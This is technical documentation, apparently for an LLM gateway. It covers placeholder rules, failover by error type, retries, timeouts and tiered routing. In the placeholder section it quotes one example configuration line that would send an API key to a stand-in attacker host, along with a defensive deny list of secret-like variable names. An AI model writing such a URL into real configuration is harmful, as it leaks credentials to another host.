---
title: Routing
description: "Which provider failures fail over, timeouts on upstream calls, cost-aware tiered routing, A/B traffic splits between routes and prompt versions, and shadow traffic."
sidebar:
  order: 3
---

Every request names a route alias whose chain lists providers to try in order; one that fails before answering (or before a stream's first chunk) is skipped for the next ([Routing policy](../design/routing-policy.md)). This page covers the strategies layered on top: tiers, A/B splits and shadow traffic. All three apply to `/v1/chat/completions`, `/v1/messages` and `/v1/responses`, streamed or not, and are validated when `routing.yaml` is loaded or reloaded.

Chains, failover, retries and circuit breakers are [Stable](feature-status.md#stable). The strategies on this page are [Beta](feature-status.md#beta).

## Placeholders in `routing.yaml`

A text value in `routing.yaml` can take part or all of itself from the environment, so one file serves several environments:

```yaml
providers:
  ollama:
    type: ollama
    baseUrl: ${OLLAMA_URL:http://localhost:11434}
  hosted:
    type: openai-compatible
    baseUrl: https://${MODELS_HOST}/v1
    apiKeyEnvVar: MODELS_API_KEY        # a name, not a placeholder
routes:
  - alias: chat
    chain:
      - { provider: hosted, model: "${CHAT_MODEL:gpt-4.1-mini}" }
      - { provider: ollama, model: llama3.2 }
```

| You write | You get |
|---|---|
| `${NAME}` | The value of `NAME`. Not set: the file is rejected, naming the setting and the placeholder |
| `${NAME:default}` | The value of `NAME`, or `default` when it is not set. The default is everything up to the closing `}` and may contain `:` |
| `$${` | A literal `${` |

- **Where values come from.** The Spring environment: environment variables, system properties, `application.yml` and command-line arguments, in the gateway and in an application on the [starter](../spring-boot-starter.md) alike. They are read when the file is loaded, at startup and on each `POST /admin/routes/reload`.
- **Where placeholders work.** In the text values of `routing.yaml`: a base URL, a model, a region, a resource, a project. Not in the names of providers, routes or settings, and not in a setting that takes a number or `true`/`false`. Inside a `{ ... }` chain member, quote the value. `cost-model.yaml` and `policies.yaml` take no placeholders.
- **A placeholder never expands a credential.** The file is rejected if a placeholder names:
  - a variable a provider uses as a credential (`apiKeyEnvVar` and the other `...EnvVar` settings, and the built-in defaults such as `OPENAI_API_KEY`), under any spelling;
  - a variable named like a secret: one containing `KEY`, `SECRET`, `TOKEN`, `PASS`, `PWD`, `CREDENTIAL`, `PRIVATE`, `AUTH`, `CERT`, `DSN`, `JDBC`, `WEBHOOK` or `COOKIE`. This is broad on purpose; rename a variable that is caught by accident;
  - one of the gateway's own settings: `AETHER_*`, `SPRING_*`, `MANAGEMENT_*`, `OTEL_*`, `GATEWAY_DB_*`;
  - a variable whose value is a URL with a password in it, or contains a provider's key.

  This is what stops `baseUrl: https://attacker.example/${OPENAI_API_KEY}` from sending a key to another host. To give a provider its key, name the variable in `apiKeyEnvVar`, or use a [stored credential](security.md#stored-provider-credentials).
- **`apiKeyEnvVar`, the other `...EnvVar` settings and `credentialsRef` take a name, not a placeholder.**
- **To allow only certain variables**, list them in `aether.security.allowed-routing-placeholders` (`AETHER_SECURITY_ALLOWED_ROUTING_PLACEHOLDERS`, comma-separated). Use it when people who can change the routing file should not be able to read the rest of the environment through it: a variable with an innocent name is otherwise expandable.
- **The address check still applies.** A base URL is checked after its placeholders are resolved, so a variable cannot point a provider at a [private address](providers.md#self-hosted-models-ollama-vllm-and-others) that is not allow-listed.

[ADR-039](../adr/039-routing-file-placeholders.md) has the threat model and what the rules do not cover.

## Which failures fail over

One rule decides whether a failed provider call is retried and then handed to the next provider in the chain. A failure that is retried is tried once more on the same provider first, with two exceptions: a provider that timed out has already cost the request a whole limit, and one that [asked for a wait](#when-a-provider-says-how-long-to-wait) would hold the request up. In both cases the next provider is tried at once. It is the same for every provider type, and the same for chat completions, streams and embeddings.

| What the provider did | Recorded as | Retried and failed over |
|---|---|---|
| Answered `408`, `429` or any `5xx` (`500`, `502`, `503`, `504`, `529`, `520` to `527` and the rest) | `provider_error` with that status | Yes |
| Refused the credentials the gateway called it with: `401`, `403`, or a `400` that [says so](#when-a-provider-refuses-the-gateways-key) | `provider_auth_failed` with that status, `401` for a `400` | [Failed over at once](#when-a-provider-refuses-the-gateways-key), without a second try on the same provider |
| Blocked the request or its answer with its own content filter | `400 content_filtered` | [No](#when-a-provider-blocks-content). The request ends, whatever other providers the route has |
| Answered any other `4xx`, one HTTP has no name for (`499`) included | `provider_error` with that status | No. The request would fail everywhere, so the error goes back to the client |
| Could not be reached: DNS, connect or TLS failure, or the connection closed before any response. Also a provider the gateway does not call because its host [has not passed the address check](providers.md#when-a-provider-host-does-not-resolve) | `502 provider_unreachable` | Yes |
| Was connected to and did not answer within its [limit](#timeouts) | `504 provider_timeout` | Failed over at once, without a second try on the same provider |
| Answered `200` with an empty body, a body that is not valid JSON or not in the provider's format, or a stream chunk that cannot be parsed | `502 provider_invalid_response` | Yes |
| Dropped the connection while the response or stream was being read, or ended a stream without saying that the answer was complete | `502 provider_connection_lost` | Yes |
| Reported an error inside an answer it had given with `200`: [each provider's own form](#errors-inside-a-200-answer) | `provider_error` with the status of that error, for example `529` for `overloaded_error` | By its status, as above |
| Has an open circuit breaker or a full bulkhead | Skipped, not called | Yes |
| Asked an earlier request to [come back later](#when-a-provider-says-how-long-to-wait) | Tried last instead of in its place (`waiting_retry_after`) | Yes |
| Has [no credentials](providers.md#missing-credentials) on the gateway: its key variable is unset or blank, its stored credential does not resolve, or its cloud credential source finds none | `401 provider_credentials_missing`, not called | Not retried; the next provider is tried |

A failure that fails over counts against that provider's circuit breaker, a timeout included; a `500` counts exactly like a `503`. A terminal `4xx` or blocked content does not, because the provider is healthy and the request is at fault. A provider with no credentials counts neither way: nothing was called, so its breaker stays as it was and the cause stays visible as `provider_credentials_missing` instead of turning into `circuit_open`. A `403` fails over and counts neither way too: it can be about one caller's request (a firewall rule, a region, a model that is not enabled), and one caller must not be able to take a provider away from the others.

When the provider with no credentials is the last one in the chain, the client gets `401 provider_credentials_missing` naming the provider.

A stream follows the table until its first chunk. After that the client already has part of an answer, so the gateway cannot switch providers: the stream ends with a final `error` event carrying the status and code from the table, and the failure counts for the provider's circuit breaker by the same rule as before the first chunk.

When every provider in the chain has failed, the client gets `502 no_healthy_provider`, and `X-Aether-Failover-Chain` lists what was tried, in the order it was tried. A provider the request came back to after a wait is there twice; one that was skipped because it had asked an earlier request [to wait](#when-a-provider-says-how-long-to-wait), and was never called for this one, is not there. A provider skipped for an open circuit, a full bulkhead or missing credentials is. There are two exceptions, both `504 provider_timeout`: the last provider called did not answer in time, or the request ran out of its [time budget](#timeouts). The message names the provider and the limit. The per-provider codes above appear as `error.type` on the [attempt spans](observability.md), in the audit log, and in the `error` event of a stream that broke part-way.

### When a provider refuses the gateway's key

A `401` or `403` from a provider is about the gateway's credentials, so the next provider in the chain is tried. The refusing provider is not asked again for that request, and a `Retry-After` on the refusal is ignored: waiting does not make a key valid. A `401` counts against the circuit breaker, a `403` does not.

Some providers answer a bad key with `400`. The gateway recognises these and reports them as `401`:

| Provider | Its answer to a bad key |
|---|---|
| Gemini | `400` with the reason `API_KEY_INVALID`; `403` for a blocked or leaked key |
| xAI | `400` whose message starts with `Incorrect API key provided`; `401` or `403` in other cases |
| Bedrock, Bedrock Converse | `403` with `UnrecognizedClientException` and similar; `400` with `IncompleteSignature` or `NotAuthorized` |
| Every other provider | `401` |

A `400` that carries another provider's name for a refused key, such as `invalid_api_key`, is read the same way, and so is an error a provider wraps in an array. Any other `400` is the request's fault and is returned.

So that a fallback does not hide an expired key:

- the attempt is recorded as `provider_auth_failed` with the status;
- every refusal is logged at `ERROR` with the provider, the status and the provider's own error code when it sends one, for example `(status 401, invalid_api_key)` or `(status 403, permission_error)`. The code tells a bad key from a key without access to that model;
- [`aether_gateway_provider_auth_failures_total`](observability.md#metrics-reference) counts them. Alert on it.

If no other provider can answer, the client gets the usual `502 no_healthy_provider`. What the provider said about the key is not passed on, logged or put in the audit log, because such messages can quote part of it. The error code appears in the log only.

A caller that brings [its own provider key](security.md#bring-your-own-provider-key) is the exception. When that key is refused, the request ends with the provider's `401` or `403` as `provider_auth_failed`: it is not served, and billed, with somebody else's key, and it does not count against the provider.

A provider also answers `403` when a valid key has no access to the model or region. That fails over too.

### When a provider blocks content

A request or answer that a provider's safety filter blocks ends with `400 content_filtered`. The message carries the provider's reason or category when it gives one. No other provider is tried, because that would be a way around the filter, and the circuit breaker does not count it. In a stream that has started, it is the final `error` event.

| Provider | What counts as blocked |
|---|---|
| OpenAI-compatible, presets, Azure OpenAI | `finish_reason: "content_filter"`, or an error with the code `content_filter`; for OpenRouter also its `403` for flagged input and its `content_policy_violation` and `refusal` errors |
| Gemini, Vertex AI (Google) | `promptFeedback.blockReason`, or a `finishReason` such as `SAFETY`, `RECITATION`, `BLOCKLIST`, `PROHIBITED_CONTENT` or `SPII` |
| Anthropic, Vertex AI (Anthropic), Bedrock | `stop_reason: "refusal"`; on Bedrock also a guardrail [whose trace shows a block](#bedrock-guardrails) |
| Bedrock Converse | `stopReason` `content_filtered`, or `guardrail_intervened` when the trace shows a block or there is no answer |
| Ollama | Has no such signal |

An answer cut off by the filter is an error even if part of it was produced, and a non-streamed call does not return the part.

A blocked answer is recorded for, and charged at the price of, the provider and model that blocked it. What it costs depends on what the provider reports:

| | The provider reports usage | It reports none |
|---|---|---|
| Not streamed, or a stream blocked before its first chunk | That usage is recorded and charged | Nothing is recorded or charged |
| A stream blocked after its first chunk | That usage is recorded and charged | The estimate made before the request is recorded and charged, as for any stream that breaks |

#### Bedrock guardrails

The gateway sends no guardrail settings of its own, but AWS applies the guardrails [enforced for your account or organization](https://docs.aws.amazon.com/bedrock/latest/userguide/guardrails-enforcements.html) to its calls. Bedrock says that a guardrail intervened both when it blocked an answer and when it only masked some text in it. Only the guardrail's trace in the response tells the two apart:

| Trace | Result |
|---|---|
| Shows something with the action `BLOCKED` | `400 content_filtered` |
| Present, nothing blocked | The answer, with the masked text, as any other |
| Absent, and the response has no message at all | `400 content_filtered` |
| Absent | The text Bedrock returned, which may be the guardrail's own message, with `finish_reason: "content_filter"` |

It is the same for Bedrock and Bedrock Converse, streamed or not. In a stream the trace comes last, so text sent before it has already reached the client. The trace quotes the original text; the gateway does not log it or pass it on.

### Errors inside a 200 answer

| Provider | Form |
|---|---|
| OpenAI-compatible, presets, Azure OpenAI | An `error` object in place of a chunk or of the answer |
| Anthropic, Vertex AI (Anthropic) | The `error` event, or an `error` object in place of the answer |
| Bedrock, Bedrock Converse | An exception frame, or an error object in place of the answer |
| Gemini, Vertex AI (Google) | An `error` object in place of a chunk or of the answer |
| Ollama | An `{"error": "..."}` line, or that object in place of the answer |

Embeddings are read the same way. An `error` field that says nothing (`null`, `""`, `{}`, `false`) next to a good answer is ignored.

A stream is complete once the provider has given a finish reason or its closing event. One that ends before that is `provider_connection_lost`, not a short answer.

### Since 1.6.0

Up to 1.6.0 each provider adapter had its own list. If you are upgrading:

- **More failures fail over.** `500`, `502`, `529` and every other `5xx` from OpenAI-compatible providers and their presets, Ollama, Azure OpenAI, Gemini and Vertex (publisher: google) used to be returned to the client on a non-streamed chat or embeddings call; they now fail over, as they already did for Anthropic, Bedrock and Vertex (publisher: anthropic). `408` now fails over for every provider.
- **A timeout has its own code.** A provider that does not answer in time is recorded as `504 provider_timeout`; it used to be `502 provider_unreachable`.
- **Two new codes.** `502 provider_invalid_response` replaces what was a `502 provider_unreachable` (malformed body) or an unhandled exception (empty body, malformed stream chunk). `502 provider_connection_lost` replaces the `provider_error` with status `200` that a stream lost part-way used to report.
- **Embeddings fail over on connection failures and timeouts.** They used to fail over on `429`, `503` and `504` only.
- **A refused gateway key fails over.** A provider's `401` or `403`, or its `400` for a bad key, used to end the request as `provider_error`, with the provider's message. It is now `provider_auth_failed` and the next provider is tried. If you relied on seeing it in the response, alert on `aether_gateway_provider_auth_failures_total` instead.
- **Blocked content has one code.** `400 content_filtered` replaces a completion with `finish_reason: "content_filter"`, or, for some providers, a `provider_invalid_response` that failed over. The completion remains for a Bedrock guardrail without a trace.
- **A failure under a `200` is no longer a success.** Streams that ended early and `error` objects inside a stream used to pass for complete answers with some providers.
- **A streamed answer says when it reached its token limit.** `finish_reason` was `stop` on streams from Gemini, Vertex (publisher: google) and Ollama whatever the reason; it is now `length` when the limit was reached, also for Ollama without streaming. Parallel tool calls that an OpenAI-compatible server streams without an `index` are no longer merged into one.

A dashboard or alert keyed on `provider_unreachable` now counts only providers that could not be reached. Add `provider_timeout`, `provider_invalid_response` and `provider_connection_lost` to keep the coverage it had.

## When a provider says how long to wait

A provider that is rate limited or overloaded often says when to come back. The gateway reads that wait from every provider type, streamed or not, in whichever of these forms the provider sends:

| Form | Documented by |
|---|---|
| `Retry-After`, in seconds or as an HTTP date | OpenAI, Anthropic, Groq, OpenRouter, Ollama, Amazon Bedrock |
| `retry-after-ms` | Azure OpenAI, OpenAI |
| `x-amz-retry-after`, in milliseconds | The AWS SDKs |
| `google.rpc.RetryInfo` in the error body | Google (Gemini, Vertex AI) |
| `X-RateLimit-Reset`, as a time in milliseconds, on a `429` only | OpenRouter |

It is used in three ways:

- **Failover never waits.** While another provider in the chain can be called, it is called at once, and the one that asked for a wait is not asked again by that request.
- **Only when no other provider can be called is the wait made:** the chain has no other provider, or the others have an open circuit breaker, a full bulkhead, no credentials, or asked for a wait themselves. The provider is then asked again after the wait it asked for, plus up to a tenth more (at most a second) so that requests turned away together do not all come back at once. The wait is part of the request's [time budget](#timeouts). If it is longer than `aether.routing.retry-after.max-wait` (`10s` unless set) or than what is left of the budget, the provider is not asked again. Nor is a wait made for a provider that would turn the request away after it: one with a full bulkhead, or one whose circuit breaker is still open by then, which its own answer may have caused. Once the circuit is open, a wait is therefore made only if it is longer than what is left of `aether.routing.circuit-breaker.open-time`. Asking again after a wait is a retry: with `aether.routing.retries.per-provider=0` no wait is made.
- **Other requests prefer another provider** until the wait is over, or for `max-wait` if that is shorter. The provider goes to the end of their chain. It is still called, without waiting, when no other provider served the request, because what it said to one request may not hold for the next. The last wait a provider asked for counts, also when it is shorter than the one before. This is kept per provider and model, in each gateway replica, and does not touch the circuit breaker. A caller that brings [its own provider key](security.md#bring-your-own-provider-key) has its own limits: it neither causes nor observes such a pause.

When no provider could serve the request, the client's `502 no_healthy_provider` carries a `Retry-After` header if at least one provider asked for a wait and none failed in a passing way without asking for one: the shortest wait any provider of the chain still asks for, in whole seconds, rounded up. The order they were tried in does not matter. After a plain `500`, a timeout or a lost connection there is no header, because that provider may work again at any moment. A provider that was not called (open circuit, full bulkhead, no credentials) or that refused the gateway's key does not count either way. The header is the wait the provider asked for, even when that is longer than `max-wait`. No other response carries a provider's wait: not a success, not a `504 provider_timeout`, and not an error that ended the chain because the request itself was at fault.

A wait that cannot be read, is negative, or is longer than 24 hours is ignored. A date is measured from the `Date` of the same response, so it does not matter if the provider's clock and the gateway's differ.

[`aether_gateway_provider_passed_over_total`](observability.md#metrics-reference) counts the requests taken to another provider because of such a wait. `AETHER_ROUTING_RETRY_AFTER_MAX_WAIT=0s` turns all of this off: a provider that asks for a wait is not asked again by the same request, and other requests call it as usual.

## Retries, circuit breakers and bulkheads

Three settings decide how much a provider in trouble is asked for. They are [properties](../configuration.md#retries-circuit-breakers-and-bulkheads) that hold for every provider and route; `routing.yaml` cannot override them.

- **Retries.** A failure that is retried is tried again on the same provider `retries.per-provider` times (1), after a short random wait, before the next provider is tried. A timeout is never retried on the same provider.
- **Circuit breaker**, one per provider and model. When `failure-rate` percent (50) of its last `window` calls (5) failed, and there were at least `minimum-calls` (3), it opens: the provider's model is skipped without a call for `open-time` (5 seconds). Then `half-open-calls` (2) are let through, and it closes or opens again on their outcome. Every retry counts as a call. State is kept in each process.
- **Bulkhead**, one per provider. A provider with `max-concurrent-calls` (50) in flight is skipped, without waiting, and the request goes to the next one. A stream holds its place until it ends.

The defaults suit many short calls. Calls that take minutes hold a bulkhead place for minutes, so size it as calls per minute times minutes per call; the [starter guide](../spring-boot-starter.md#resilience-and-timeouts) works through an example that applies to the gateway too.

## Attempt counts

One number says how often providers were called for a request: **every call that reached a provider, retries and failovers included, and zero when nothing was called**. It is the same number, for the same request, everywhere it appears:

| Where | Name |
|---|---|
| Response header, chat and embeddings | `X-Aether-Attempts` |
| Request log, and the admin views of it | `attempt_count` |
| Audit export | `attemptCount` |
| Traces | `aether.failover.attempt_count` on the `chat` and `embeddings` spans |
| The answer in Java (starter) | `upstreamAttempts()` on `Completion`, `ProviderError`, `EmbeddingOutcome.Success` and a stream's `StreamAttribution` |
| Spring AI | `AetherMetadata.ATTEMPTS`, and `error().upstreamAttempts()` on a failure |
| TestKit | `GatewayCall.upstreamAttempts()` |

**Not attempts**, because nothing is sent to the provider: one passed over for missing credentials, an open circuit, a full bulkhead, no embeddings API, a parameter it would ignore on a [strict](api.md#sampling-and-output-length) request, or a wait it had asked an earlier request for. An answer from the cache made no attempt either. A call that was cut at its time limit, or cancelled while the provider was working on it, did. So did one that a provider's adapter turned down because that provider cannot take the request's content, and one the gateway's address check refused (`provider_unreachable`: a host that does not resolve or is not allowed), although nothing was sent in either case.

`X-Aether-Failover-Chain` (`failover_chain`, `failoverChain()`) lists the providers that were **tried**, in the order they were: a retry does not repeat the name, a provider the request came back to after a wait appears twice, and one turned away by its circuit, bulkhead, credentials or missing API is listed although it was not called. So the chain can name two providers while the count is 1, or 0. A provider left out for strictness, or for a wait asked of an earlier request and never called for this one, is not in it.

The header is absent on a request refused before it was routed (authentication, quota, rate limit, budget, policy, PII); its log row says 0. A batch is one log row with 1, and so is an MCP tool call, a denied one included. The calls the gateway makes for itself on a request's behalf, to a tier or injection classifier or a cache judge, are not in that request's count: a classifier or judge call that completes, or that fails after the provider reported usage, is logged in a row of its own. One that fails without reported usage writes no row, and neither does one the key's quota or its customer's budget refuses, so those calls to a provider appear in no row.

A [`ProviderAttemptObserver`](../spring-boot-starter.md#watching-attempts), the attempt spans and the TestKit's `attempts()` report one more thing than the count: the providers that were passed over for an open circuit, a full bulkhead, missing credentials, no embeddings API or an earlier wait, each with the reason (`circuit_open`, `bulkhead_full`, `provider_credentials_missing`, `embeddings_not_supported`, `waiting_retry_after`), on streamed calls as on any other. On an `AttemptOutcome`, `reachedAProvider()` says whether the provider was called, which is what the count counts, and `triedTheProvider()` whether it is in the failover chain: both are true for a provider that failed, only the second for one with an open circuit, and neither for an earlier wait. A provider left out for strictness is not reported, except by the one request that finds out: a provider that could not be built when the routing file was loaded is built by the first request that calls it, and if that request is strict and the provider would ignore one of its parameters, the try is reported as `would_ignore_parameter`. The caller's answer is the one the next request gets.

### Counts before and after 1.6.0

Up to 1.6.0 the header and the log meant something different on each endpoint. **Rows already in the request log keep the old number**; nothing rewrites them, so a chart over `attempt_count` changes meaning at the upgrade. No database migration is involved.

Examples for a route of two providers with one retry each. Chat completions (streamed or not, and the Messages and Responses endpoints):

| Request | Up to 1.6.0 | Now |
|---|---|---|
| Served at once, or on a retry | 1, 2 | 1, 2 |
| Primary tried twice, fallback served | 1 (tries on the fallback) | 3 |
| Every provider failed | 2 (providers tried) | 4 |
| Primary tried twice, fallback refused the request | 1 | 3 |
| Every circuit open | 2 | 0 |
| No route for the model | 1 | 0 |
| Answered from the cache | no header; log and traces 1 | header, log and traces 0 |

`POST /v1/embeddings` already counted every call, except for providers with no embeddings API:

| Request | Up to 1.6.0 | Now |
|---|---|---|
| Primary has no embeddings API, fallback served | 2 | 1 |
| No provider on the route has one (`400 embeddings_not_supported`) | 2 | 0 |

A streamed call now also tells its observer about a provider passed over for an open circuit or a full bulkhead, as a call that is not streamed always did. That adds an `attempt` span, and an entry to the TestKit's `attempts()` and `attemptedProviders()`. A stream given up on before its first chunk now has a `StreamAttribution`.

TestKit assertions on streamed calls may have to be updated. `attempted(...)` now lists every provider that was turned away, also a retry turned away because the circuit opened during the call, without any `openCircuit` in the test. With `maxRetriesPerProvider(2)` and the TestKit's default circuit, which opens after 2 failures, a stream whose primary `a` keeps failing and whose fallback is `b` listed `a, a, b` before and lists `a, a, a (circuit_open), b` now, so `attempted("a", "a", "b")` becomes `attempted("a", "a", "a", "b")`. Likewise a stream test with the primary's circuit open that said `attempted("fallback")` needs `attempted("primary", "fallback")`. Assert `upstreamAttempts()` or `failoverChain()` on `lastCall()` to speak about calls.

`madeNoProviderCalls()` keeps passing where it did, and `failedOverFrom(a).to(b)` mostly does. It speaks of the first time the router moved on from `a`, which can now be a turn that was passed over: on a streamed route `a:m1`, `b`, `a:m2`, `c` with the circuit of `a:m1` open, `b` and `a:m2` failing and `c` serving, `failedOverFrom("a").to("c")` passed before and fails now, while `failedOverFrom("a").to("b")` passes.

`attemptCount()` still returns what it did. It is deprecated and will be removed in 2.0: use `upstreamAttempts()`.

## Timeouts

No call to a provider is unbounded. A provider that accepts a request and then says nothing is cut off, recorded as `504 provider_timeout`, counted against its circuit breaker, and the request moves on to the next provider in the chain. The same limits apply to every provider type and to chat completions, streams and embeddings.

| Limit | What it bounds | Default |
|---|---|---|
| `connect` | Opening the connection to the provider. Running out is `502 provider_unreachable`: the provider never had the request | `5s` |
| `response` | A call that is not streamed (chat or embeddings): the whole answer, from the start of the attempt | `5m` |
| `firstChunk` | A streamed call: its first chunk, from the start of the attempt | `5m` |
| `streamIdle` | A streamed call: the longest silence between two chunks | `2m` |
| `request` | The whole request across every attempt, retries, the waits between them and failovers included. For a stream, until its first chunk | `10m` |
| `batchTransfer` | A call a [batch](api.md) makes to its provider: uploading input, creating the batch, asking for its status, downloading results. It takes the place of `response` for those calls, which move whole files. Set for the whole gateway only | `30m` |

Every attempt gets its own limit or what is left of `request`, whichever is shorter. A provider that times out is not asked again for the same request: the next provider is tried at once, so a silent provider costs a request one limit.

The defaults are generous on purpose. Nothing bounded a call before these limits existed, and a call to a reasoning model that is not streamed can rightly take minutes, so the defaults only stop a call that would otherwise hang. **Set shorter limits on routes that serve fast models**: with the defaults a silent provider holds a request for five minutes before the next one is tried. [Fast failover](#fast-failover) has a recipe.

### Setting limits

The defaults for the whole gateway are [properties](../configuration.md#upstream-timeouts) (`AETHER_ROUTING_TIMEOUTS_RESPONSE=90s`, and so on). A provider and a chain route can each set their own in `routing.yaml`:

```yaml
providers:
  local-llama:
    type: ollama
    baseUrl: http://ollama.internal:11434
    timeouts:
      connect: 1s          # on the same network: fail fast
      response: 10m        # a slow machine
      firstChunk: 5m

routes:
  - alias: autocomplete
    chain:
      - { provider: groq, model: llama-3.1-8b-instant }
      - { provider: openai, model: gpt-4o-mini }
    timeouts:
      request: 10s         # the whole request, however many providers it tries
      response: 3s
      firstChunk: 2s
      streamIdle: 5s
```

- **Precedence.** A route's value wins over its provider's, and a provider's over the global one.
- **Where each limit goes.** A provider sets `connect`, `response`, `firstChunk` and `streamIdle`. A route sets `request`, `response`, `firstChunk` and `streamIdle`. `request` on a provider and `connect` on a route are errors, and so is `batchTransfer` on either: it is a [property](../configuration.md#upstream-timeouts) for the whole gateway. A [tiered](#cost-aware-tiered-routing) or [A/B](#ab-traffic-split-between-routes) route has no chain of its own; set limits on the chain routes it chooses between.
- **Values.** A number with a unit (`400ms`, `30s`, `2m`, `1h`) or an ISO-8601 duration (`PT30S`). A bare number is refused, since its unit would be a guess. A limit must be longer than zero and at most `1h`. The two-word names may also be written `first_chunk` and `stream_idle`. The properties take exactly the same values, so `30` is refused there too and never read as 30 milliseconds.
- **Validation and reload.** A block with an unknown limit, an unreadable value or one out of range stops the gateway from starting, and a reload that contains one is refused with `400` and the reason, naming the provider or the route, while the previous limits keep serving. `POST /admin/routes/reload` applies changed limits without a restart.

### Fast failover

For a route that serves people who are waiting, set limits that match the model. With these a provider that stops answering costs a request thirty seconds, not five minutes, before the next one is tried:

```yaml
routes:
  - alias: chat
    chain:
      - { provider: openai, model: gpt-4o-mini }
      - { provider: gemini, model: gemini-2.5-flash }
    timeouts:
      response: 30s        # a whole answer that is not streamed
      firstChunk: 30s      # a stream's first chunk
      streamIdle: 15s      # silence in the middle of a stream
```

`request` is left at its default here, so the chain has time for every provider in it. Lower it too if the client gives up sooner than that. Keep the long defaults, or raise them, on routes for reasoning models and long answers that are not streamed.

### What happens at a limit

- **A call that is not streamed** is cut at `response`. The upstream HTTP call is cancelled and its connection closed.
- **A stream** that has not sent its first chunk by `firstChunk` is cut and fails over like any other failure before the first chunk. One that goes silent for `streamIdle` after that ends with the final `error` event, code `provider_timeout`, because the client already has part of an answer.
- **The request moves on at once.** A provider that timed out is not tried a second time for that request. A provider that failed another way (a `503`, a refused connection) is still tried once more first, after a short wait that comes out of `request`; a wait that would outlast what is left of `request` is skipped and the next provider is tried.
- **A slow reader is not a silent provider.** `firstChunk` and `streamIdle` count only the time in which the gateway was waiting for the provider. A client that reads a stream slowly, or stops reading it, does not make the stream time out, and nothing is recorded against the provider.
- **A client that disconnects** cancels the upstream call it was waiting for, streamed or not. The request ends as `499 request_cancelled`, no other provider is tried, and nothing is recorded against the provider. What it had reserved [is given back](api.md#requests-that-end-early).
- **What a call has to wait for first counts too.** Fetching a cloud credential, or looking a provider's host up again, is part of the attempt: `response` or `firstChunk` cuts it like the call itself.
- **The provider's bulkhead slot** comes back when its call has really ended, so a hung provider cannot fill its bulkhead with calls nobody is waiting for.

### Upgrading from 1.6.0

Up to 1.6.0 nothing bounded an upstream call. The only limit was a request budget of ten seconds that was checked between attempts, never during one, so a provider that accepted a request and did not answer held it until the client gave up ([#193](https://github.com/Ashish-CodeJourney/aether-gateway/issues/193)). If you are upgrading:

- **Slow calls that used to finish may now be cut.** A non-streamed call that takes longer than five minutes, a stream whose first chunk takes longer than five minutes, or one that pauses for more than two minutes between chunks now ends as `provider_timeout`. Raise the limit on the route or the provider for models that need it.
- **A provider that times out is not tried a second time.** Every other retryable failure is still tried once more on the same provider before the next one.
- **A request that runs out of time answers `504 provider_timeout`**, as does a chain whose last provider timed out. Both used to be `502 no_healthy_provider`.
- **The request budget is ten minutes, not ten seconds**, and is enforced while a provider is being waited for. The waits before retries come out of it.
- **Batch calls are bounded too**, by `aether.routing.timeouts.batch-transfer` (thirty minutes unless set).
- **Upstream calls use the JDK's HTTP client** in place of Reactor Netty. Tuning that was done through Reactor Netty system properties no longer applies; the JDK client reads `jdk.httpclient.*`.
- **Upstream calls now go through the JVM's proxy settings.** The JDK client honours the standard system properties (`-Dhttps.proxyHost`, `-Dhttps.proxyPort`, `-Dhttp.proxyHost`, `-Dhttp.proxyPort`, `-Dhttp.nonProxyHosts`) for every call, streamed or not; up to 1.6.0 the gateway ignored them. If your JVM already sets them for another reason, calls to providers now go through that proxy: name the providers that must be called directly in `http.nonProxyHosts`. The `HTTPS_PROXY` environment variable is not read; pass the properties in `JAVA_TOOL_OPTIONS`.
- **An unexpected exception before a stream's first chunk**, such as a bug in a custom provider type, answers `500 internal_error` with the usual attempt headers and an entry in the request log. After a failover it used to arrive as a broken `200`.

### Custom provider types

An adapter built by your own [`ProviderAdapterFactory`](providers.md) is bounded by the gateway like any other: an attempt that outlives its limit is abandoned, its thread is interrupted, and the request moves on. To have the adapter's own HTTP client close its connection at the same moment, read the limits from `context.timeouts()` when the factory builds it (they already include that provider's `timeouts:` block) and honour thread interruption. An adapter that ignores both keeps its bulkhead slot until its call returns. Guard shared state such as a token cache with a lock a thread can be interrupted in (`ReentrantLock.lockInterruptibly`), not with `synchronized`, when the guarded code calls the network. Do the I/O of `invokeStreaming` on subscription, not in the method itself: the gateway bounds the stream, not the call that creates it. An exception that `invokeStreaming` throws is treated like one its stream ends with: a `ProviderStreamException` is retried and fails over by the usual rules, a `ToolsNotSupportedException` ends the request with `400 tools_not_supported` and is not held against the provider, and any other ends the request and counts against the provider's circuit breaker, as one that `invoke` throws does.

The adapter does not run on the thread of the request. A tracing library's current span is carried over: Micrometer's observation (and every thread-local registered with its context propagation) and OpenTelemetry's context are current while `invoke` runs and while the stream of `invokeStreaming` is subscribed to. For a thread-local of your own, register an accessor with Micrometer's `ContextRegistry` or a `CallerContextCarrier` with Java's `ServiceLoader`; otherwise the adapter does not see it.

## Cost-aware tiered routing

[Beta](feature-status.md#beta) · Completed in 1.6.0; reported savings are estimates.

A tiered route sends easy prompts to a cheap route and the rest to a strong one. Each tier is an ordinary chain route, so any provider can be on either side:

```yaml
routes:
  - alias: smart-cheap
    chain:
      - { provider: groq-main, model: llama-3.1-8b-instant }
      - { provider: ollama-local, model: llama3.2 }
  - alias: smart-strong
    chain:
      - { provider: openai-main, model: gpt-4.1 }
      - { provider: gemini-main, model: gemini-2.5-pro }
  - alias: smart
    strategy: tiered
    mode: shadow            # or active (the default)
    tiers:
      cheap: smart-cheap
      strong: smart-strong
    classifier:             # optional; these are the defaults
      type: heuristic
      maxPromptChars: 2000
      maxMessages: 6
```

Clients call `"model": "smart"`. The heuristic picks **strong** when the request offers or uses tools, contains a code fence, exceeds `maxPromptChars` of message content, or has more than `maxMessages` messages; otherwise **cheap**. Any classifier failure picks strong.

**Model-based classifier.** A small model can judge instead:

```yaml
    classifier:
      type: model
      route: smart-cheap    # any chain route in this file
      timeoutMs: 300        # optional; default 500
```

It receives the latest user message (up to 4,000 characters) and must answer `cheap` or `strong`. A timeout, error or other answer picks strong. It adds up to `timeoutMs` latency, shadow mode included. It is not called when `X-Aether-Tier` forces a tier. The call is billed to the caller: reserved against the key's quota and customer budget (if either rejects it, strong serves without calling it), logged as its own request-log row with the classifier route as `route_alias`, and counted in cost metrics.

| Behaviour | Detail |
|---|---|
| Shadow mode | `mode: shadow` serves everything from strong and only records the classifier's choice. Switch to `active` once satisfied |
| Forcing a tier | `X-Aether-Tier: cheap` or `strong`, in either mode; other values are `400 invalid_request`; ignored on non-tiered routes |
| Failover | Within the chosen tier's chain only; never to the other tier |
| Headers | `X-Aether-Tier` (served) and `X-Aether-Tier-Classified` (chosen) |
| Request log | Tiered alias as `route_alias`, plus `tier`, `tier_classified` |
